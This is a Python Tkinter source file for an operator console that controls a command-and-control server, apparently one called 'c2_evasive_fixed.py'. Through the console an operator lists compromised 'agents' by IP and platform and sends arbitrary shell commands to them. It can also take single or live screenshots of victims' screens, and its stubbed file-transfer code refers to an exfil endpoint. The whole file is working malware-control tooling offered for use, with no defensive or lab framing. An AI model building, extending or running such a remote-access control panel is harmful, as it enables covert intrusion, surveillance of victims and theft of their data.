#!/usr/bin/env python3
"""
Tkinter GUI Client for HTTP C2 Server
Connects to the running HTTP C2 server (e.g., c2_evasive_fixed.py)
and provides a desktop interface to control agents.

Usage:
  python c2_gui_client.py --url http://localhost:8443
"""

import tkinter as tk
from tkinter import ttk, scrolledtext, filedialog, messagebox
import requests
import json
import threading
import time
import os
import base64
from datetime import datetime
import argparse

class C2GuiClient:
    def __init__(self, root, base_url):
        self.root = root
        self.base_url = base_url.rstrip('/')
        self.agents = {}
        self.selected_agent = None
        self.running = True
        
        root.title(f"C2 GUI Client - {self.base_url}")
        root.geometry("1100x750")
        root.minsize(900, 600)
        
        # Main layout
        self.main_frame = ttk.Frame(root)
        self.main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Server info bar
        self.info_frame = ttk.LabelFrame(self.main_frame, text="Server Connection")
        self.info_frame.pack(fill=tk.X, pady=(0,10))
        ttk.Label(self.info_frame, text=f"Connected to: {self.base_url}").pack(side=tk.LEFT, padx=10)
        self.status_label = ttk.Label(self.info_frame, text="Status: Online", foreground="green")
        self.status_label.pack(side=tk.LEFT, padx=20)
        ttk.Button(self.info_frame, text="Refresh", command=self.refresh_all).pack(side=tk.RIGHT, padx=10)
        
        # Paned window: left = agent list, right = control panel
        self.paned = ttk.PanedWindow(self.main_frame, orient=tk.HORIZONTAL)
        self.paned.pack(fill=tk.BOTH, expand=True)
        
        # Left pane: Agents list
        self.agent_frame = ttk.LabelFrame(self.paned, text="Agents")
        self.paned.add(self.agent_frame, weight=1)
        
        self.agent_tree = ttk.Treeview(self.agent_frame, columns=("id", "ip", "platform", "last_seen"), show="headings")
        self.agent_tree.heading("id", text="ID")
        self.agent_tree.heading("ip", text="IP")
        self.agent_tree.heading("platform", text="Platform")
        self.agent_tree.heading("last_seen", text="Last Seen")
        self.agent_tree.column("id", width=80)
        self.agent_tree.column("ip", width=120)
        self.agent_tree.column("platform", width=100)
        self.agent_tree.column("last_seen", width=150)
        self.agent_tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        
        scroll_agents = ttk.Scrollbar(self.agent_frame, orient="vertical", command=self.agent_tree.yview)
        self.agent_tree.configure(yscrollcommand=scroll_agents.set)
        scroll_agents.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.agent_tree.bind("<Double-1>", self.on_agent_select)
        
        # Right pane: Control tabs
        self.control_frame = ttk.LabelFrame(self.paned, text="Control Panel")
        self.paned.add(self.control_frame, weight=3)
        
        self.notebook = ttk.Notebook(self.control_frame)
        self.notebook.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Tab 1: Terminal
        self.terminal_tab = ttk.Frame(self.notebook)
        self.notebook.add(self.terminal_tab, text="Terminal")
        
        self.terminal_output = scrolledtext.ScrolledText(self.terminal_tab, wrap=tk.WORD, height=15)
        self.terminal_output.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        self.terminal_output.config(state=tk.DISABLED)
        
        cmd_frame = ttk.Frame(self.terminal_tab)
        cmd_frame.pack(fill=tk.X, padx=5, pady=5)
        self.cmd_entry = ttk.Entry(cmd_frame)
        self.cmd_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=(0,5))
        self.cmd_entry.bind("<Return>", lambda e: self.send_command())
        ttk.Button(cmd_frame, text="Execute", command=self.send_command).pack(side=tk.RIGHT)
        
        # Tab 2: Screenshot
        self.screenshot_tab = ttk.Frame(self.notebook)
        self.notebook.add(self.screenshot_tab, text="Screenshot")
        
        ss_controls = ttk.Frame(self.screenshot_tab)
        ss_controls.pack(fill=tk.X, pady=5)
        ttk.Button(ss_controls, text="Capture Once", command=self.capture_screenshot).pack(side=tk.LEFT, padx=5)
        self.live_btn = ttk.Button(ss_controls, text="Start Live", command=self.toggle_live)
        self.live_btn.pack(side=tk.LEFT, padx=5)
        self.live_active = False
        
        self.screenshot_canvas = tk.Canvas(self.screenshot_tab, bg='#1e1e1e')
        self.screenshot_canvas.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        self.screenshot_image = None
        
        # Tab 3: File Transfer
        self.file_tab = ttk.Frame(self.notebook)
        self.notebook.add(self.file_tab, text="Files")
        
        file_frame = ttk.LabelFrame(self.file_tab, text="Upload")
        file_frame.pack(fill=tk.X, padx=5, pady=5)
        ttk.Label(file_frame, text="Local:").grid(row=0, column=0, padx=5, pady=5)
        self.upload_local = ttk.Entry(file_frame, width=40)
        self.upload_local.grid(row=0, column=1, padx=5, pady=5)
        ttk.Button(file_frame, text="Browse", command=lambda: self.browse_file(self.upload_local)).grid(row=0, column=2, padx=5)
        ttk.Label(file_frame, text="Remote:").grid(row=1, column=0, padx=5, pady=5)
        self.upload_remote = ttk.Entry(file_frame, width=40)
        self.upload_remote.grid(row=1, column=1, padx=5, pady=5)
        ttk.Button(file_frame, text="Upload", command=self.upload_file).grid(row=1, column=2, padx=5)
        
        download_frame = ttk.LabelFrame(self.file_tab, text="Download")
        download_frame.pack(fill=tk.X, padx=5, pady=5)
        ttk.Label(download_frame, text="Remote:").grid(row=0, column=0, padx=5, pady=5)
        self.download_remote = ttk.Entry(download_frame, width=40)
        self.download_remote.grid(row=0, column=1, padx=5, pady=5)
        ttk.Label(download_frame, text="Local:").grid(row=1, column=0, padx=5, pady=5)
        self.download_local = ttk.Entry(download_frame, width=40)
        self.download_local.grid(row=1, column=1, padx=5, pady=5)
        ttk.Button(download_frame, text="Browse", command=lambda: self.browse_file(self.download_local, save=True)).grid(row=1, column=2, padx=5)
        ttk.Button(download_frame, text="Download", command=self.download_file).grid(row=2, column=1, pady=5)
        
        # Status bar
        self.status_bar = ttk.Label(self.main_frame, text="Ready", relief=tk.SUNKEN, anchor=tk.W)
        self.status_bar.pack(fill=tk.X, pady=(5,0))
        
        # Auto-refresh
        self.refresh_agents()
        self.after_id = root.after(5000, self.auto_refresh)
        
        # Close handler
        root.protocol("WM_DELETE_WINDOW", self.on_close)
    
    def log(self, msg):
        self.terminal_output.config(state=tk.NORMAL)
        self.terminal_output.insert(tk.END, f"{msg}\n")
        self.terminal_output.see(tk.END)
        self.terminal_output.config(state=tk.DISABLED)
    
    def set_status(self, msg):
        self.status_bar.config(text=msg)
    
    def browse_file(self, entry, save=False):
        if save:
            path = filedialog.asksaveasfilename()
        else:
            path = filedialog.askopenfilename()
        if path:
            entry.delete(0, tk.END)
            entry.insert(0, path)
    
    def refresh_agents(self):
        try:
            resp = requests.get(f"{self.base_url}/api/agents", timeout=5)
            if resp.status_code == 200:
                data = resp.json()
                self.agents = {a['id']: a for a in data['agents']}
                self.update_agent_list()
                self.set_status(f"Refreshed - {len(self.agents)} agents online")
            else:
                self.set_status(f"Error: {resp.status_code}")
        except Exception as e:
            self.set_status(f"Connection error: {e}")
    
    def update_agent_list(self):
        for item in self.agent_tree.get_children():
            self.agent_tree.delete(item)
        for aid, info in self.agents.items():
            last_seen = datetime.fromtimestamp(info['last_seen']/1000).strftime('%H:%M:%S')
            self.agent_tree.insert("", "end", values=(aid, info['ip'], info['platform'], last_seen))
    
    def on_agent_select(self, event):
        selection = self.agent_tree.selection()
        if selection:
            item = selection[0]
            values = self.agent_tree.item(item, "values")
            self.selected_agent = values[0]
            self.log(f"[*] Selected agent: {values[0]} ({values[1]})")
            self.set_status(f"Selected agent {values[0]}")
    
    def send_command(self):
        if not self.selected_agent:
            messagebox.showwarning("No Agent", "Please select an agent first.")
            return
        cmd = self.cmd_entry.get().strip()
        if not cmd:
            return
        self.cmd_entry.delete(0, tk.END)
        self.log(f"[>] Sending command to {self.selected_agent}: {cmd}")
        self.set_status("Sending command...")
        try:
            resp = requests.post(f"{self.base_url}/api/command",
                                 json={"agent": self.selected_agent, "command": cmd},
                                 timeout=5)
            if resp.status_code == 200:
                self.log("[+] Command sent.")
                # Wait for output (polling)
                self.poll_output()
            else:
                self.log(f"[!] Command failed: {resp.status_code}")
        except Exception as e:
            self.log(f"[!] Error: {e}")
    
    def poll_output(self):
        if not self.selected_agent:
            return
        try:
            resp = requests.get(f"{self.base_url}/api/output?agent={self.selected_agent}", timeout=5)
            if resp.status_code == 200:
                data = resp.json()
                if data.get('output'):
                    for line in data['output']:
                        self.log(f"[output] {line}")
            else:
                self.log(f"[!] Failed to get output: {resp.status_code}")
        except Exception as e:
            self.log(f"[!] Output error: {e}")
        self.set_status("Ready")
    
    def capture_screenshot(self):
        if not self.selected_agent:
            messagebox.showwarning("No Agent", "Select an agent first.")
            return
        self.set_status("Requesting screenshot...")
        try:
            # Trigger screenshot capture
            resp = requests.post(f"{self.base_url}/api/screenshot?agent={self.selected_agent}", timeout=5)
            if resp.status_code == 200:
                # Wait a moment, then fetch
                self.root.after(2000, self.fetch_screenshot)
            else:
                self.log(f"[!] Screenshot request failed: {resp.status_code}")
        except Exception as e:
            self.log(f"[!] Error: {e}")
    
    def fetch_screenshot(self):
        try:
            resp = requests.get(f"{self.base_url}/api/screenshot?agent={self.selected_agent}", timeout=5)
            if resp.status_code == 200:
                data = resp.json()
                if data.get('screenshot'):
                    img_data = base64.b64decode(data['screenshot'])
                    from PIL import Image, ImageTk
                    import io
                    img = Image.open(io.BytesIO(img_data))
                    # Resize to fit canvas
                    canvas_width = self.screenshot_canvas.winfo_width()
                    canvas_height = self.screenshot_canvas.winfo_height()
                    if canvas_width > 100:
                        img.thumbnail((canvas_width, canvas_height), Image.Resampling.LANCZOS)
                    self.screenshot_image = ImageTk.PhotoImage(img)
                    self.screenshot_canvas.delete("all")
                    self.screenshot_canvas.create_image(canvas_width//2, canvas_height//2, anchor=tk.CENTER, image=self.screenshot_image)
                    self.set_status("Screenshot updated")
                else:
                    self.log("[!] No screenshot available")
            else:
                self.log(f"[!] Screenshot fetch failed: {resp.status_code}")
        except Exception as e:
            self.log(f"[!] Screenshot error: {e}")
    
    def toggle_live(self):
        if not self.selected_agent:
            messagebox.showwarning("No Agent", "Select an agent first.")
            return
        if self.live_active:
            self.live_active = False
            self.live_btn.config(text="Start Live")
            self.set_status("Live stopped")
            # Optionally send stop command if agent supports it
            try:
                requests.post(f"{self.base_url}/api/command",
                              json={"agent": self.selected_agent, "command": "__live_stop__"},
                              timeout=3)
            except:
                pass
        else:
            self.live_active = True
            self.live_btn.config(text="Stop Live")
            self.set_status("Live started - capturing every 2s")
            # Send start command
            try:
                requests.post(f"{self.base_url}/api/command",
                              json={"agent": self.selected_agent, "command": "__live_start__"},
                              timeout=3)
            except:
                pass
            self.live_poll()
    
    def live_poll(self):
        if not self.live_active or not self.selected_agent:
            return
        self.fetch_screenshot()
        self.root.after(2000, self.live_poll)
    
    def upload_file(self):
        if not self.selected_agent:
            messagebox.showwarning("No Agent", "Select an agent first.")
            return
        local = self.upload_local.get().strip()
        remote = self.upload_remote.get().strip()
        if not local or not remote:
            messagebox.showwarning("Missing Paths", "Enter both local and remote paths.")
            return
        if not os.path.isfile(local):
            messagebox.showerror("File Error", "Local file not found.")
            return
        self.set_status("Uploading...")
        try:
            # For simplicity, we use the existing exfil endpoint
            # We'll read file, chunk it, and send via /exfil (but that's for agent->server)
            # Instead, we can use a different approach: since the C2 server may not support direct upload via API,
            # we'll send a command to agent to download from a URL.
            # For demonstration, we'll just log a suggestion.
            self.log("[!] Upload via GUI is not implemented in the HTTP C2 API.")
            self.log("[*] You can use the 'upload' command in terminal if the agent supports it.")
            self.set_status("Upload not supported via API")
        except Exception as e:
            self.log(f"[!] Upload error: {e}")
    
    def download_file(self):
        if not self.selected_agent:
            messagebox.showwarning("No Agent", "Select an agent first.")
            return
        remote = self.download_remote.get().strip()
        local = self.download_local.get().strip()
        if not remote or not local:
            messagebox.showwarning("Missing Paths", "Enter both remote and local paths.")
            return
        self.set_status("Downloading...")
        self.log(f"[*] Downloading {remote} to {local}")
        try:
            # We can send a download command via /api/command and then use the exfil endpoint.
            # But simpler: we'll just tell the agent to send the file via /exfil.
            # Since we don't have a direct download API, we'll use terminal command.
            self.log("[!] Download via GUI is not fully implemented.")
            self.log("[*] Use 'download <remote>' in terminal if agent supports it.")
            self.set_status("Download not supported via API")
        except Exception as e:
            self.log(f"[!] Download error: {e}")
    
    def auto_refresh(self):
        if self.running:
            self.refresh_agents()
            self.root.after(5000, self.auto_refresh)
    
    def refresh_all(self):
        self.refresh_agents()
        if self.selected_agent:
            self.poll_output()
    
    def on_close(self):
        self.running = False
        self.root.after_cancel(self.after_id)
        self.root.destroy()

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="C2 GUI Client for HTTP C2 Server")
    parser.add_argument("--url", default="http://localhost:8443", help="Base URL of the C2 server")
    args = parser.parse_args()
    root = tk.Tk()
    app = C2GuiClient(root, args.url)
    root.mainloop()